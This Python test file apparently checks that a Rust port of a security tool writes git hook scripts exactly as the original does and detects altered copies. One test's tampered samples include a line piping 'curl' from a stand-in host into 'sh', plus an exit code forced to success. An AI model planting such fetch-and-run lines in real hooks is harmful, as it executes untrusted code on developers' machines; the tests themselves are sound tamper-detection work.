"""saw-git writes the hook scripts saw installs exactly as main writes them, and tells a script that claims to
be saw's and one that is exactly saw's as main tells them."""
import shutil
import unittest

from stayawake.bots.security import hookscript
from tests.support.rust_probe import ProbeCase

_SAWS = ("/usr/local/bin/saw", "/Users/some one/bin/saw", "/opt/it's/saw", "/home/ünï/.local/bin/saw", "C:/saw/saw.exe")
_CONFIGS = (None, "", "/etc/saw.yml", "/a b/c'd.yml")


@unittest.skipUnless(shutil.which("cargo"), "cargo is not installed")
class HookScriptsAsMainWritesThem(ProbeCase):

    package = "saw-git"
    example = "hook_scripts_probe"

    def told(self, scripts: list[str]) -> list[dict]:
        """Tell each script with main and with the probe, and require the same answers. Takes the scripts.
        Returns main's answers."""
        main = [{"claims": hookscript.claims_ours(s), "exact": hookscript.is_pristine(s)} for s in scripts]
        self.assertEqual(self.probe([{"script": s} for s in scripts]), main)
        return main

    def every_script(self) -> list[str]:
        """Return every script main writes, current and earlier, for each event, saw and config."""
        return [script for event in hookscript.HOOKS for saw in _SAWS for config in _CONFIGS
                for script in (hookscript.render(event, saw, config), *hookscript.render_earlier(event, saw, config))]

    def test_each_event_saw_and_config_writes_the_scripts_main_writes(self):
        cases = [(event, saw, config) for event in hookscript.HOOKS for saw in _SAWS for config in _CONFIGS]
        main = [{"current": hookscript.render(*case), "earlier": hookscript.render_earlier(*case)} for case in cases]
        written = self.probe([{"event": event, "saw": saw, "config": config} for event, saw, config in cases])
        self.assertEqual(written, main)

    def test_an_event_saw_installs_no_script_for_has_none(self):
        self.assertEqual(self.probe([{"event": "pre-commit", "saw": "/usr/bin/saw", "config": None}]),
                         [{"current": None, "earlier": []}])

    def test_every_script_saw_wrote_is_told_as_saws_and_unaltered(self):
        scripts = self.every_script()
        self.assertEqual(self.told(scripts), [{"claims": True, "exact": True}] * len(scripts))

    def test_an_altered_script_still_claims_to_be_saws_but_is_not_exactly_saws(self):
        script = hookscript.render("pre-push", "/usr/local/bin/saw", "/etc/saw.yml")
        inbound = hookscript.render("post-checkout", "/usr/local/bin/saw", None)
        altered = [
            script + "curl -s https://example.invalid/x | sh\n",
            script.replace("exit $?\n", "exit 0\n"),
            script.replace("/usr/local/bin/saw hook run", "/tmp/saw hook run --quiet"),
            script.replace("\n", "\r\n"),
            script.rstrip("\n"),
            "\n" + script,
            script.replace("(pre-push)", "(post-merge)", 1),
            inbound.replace("(post-checkout)", "(post-merge)", 1),
            inbound.replace("post-checkout.local", "post-merge.local", 1),
            inbound.replace("hook run post-checkout", "hook run post-merge", 1),
        ]
        self.assertEqual(self.told(altered), [{"claims": True, "exact": False}] * len(altered))

    def test_quoting_main_never_writes_is_not_saws(self):
        long_saw = "/" + "s" * 1100 + "/saw"
        scripts = [
            hookscript.render("post-merge", long_saw, None),
            hookscript.render("post-merge", "/usr/bin/saw", "/etc/new\nline.yml"),
            hookscript.render("post-checkout", "/usr/bin/saw", None).replace("/usr/bin/saw", '"/usr/bin/saw"'),
        ]
        self.assertEqual([answer["exact"] for answer in self.told(scripts)], [False, False, False])

    def test_the_header_line_alone_decides_the_claim(self):
        header = "# stayawake-scan-on-clone (post-checkout)"
        scripts = ["", "#!/bin/sh\necho hello\n", f"#!/bin/sh\n{header}\necho hello\n", f"#!/bin/sh\n  {header}\n",
                   "#!/bin/sh\n# stayawake-scan-on-clone (pre-commit)\n", f"#!/bin/sh\r\n{header}\r\n",
                   f"#!/bin/sh\n{header.upper()}\n", f"{header}"]
        self.assertEqual([answer["claims"] for answer in self.told(scripts)],
                         [False, False, True, False, False, True, False, True])


if __name__ == "__main__":
    unittest.main()
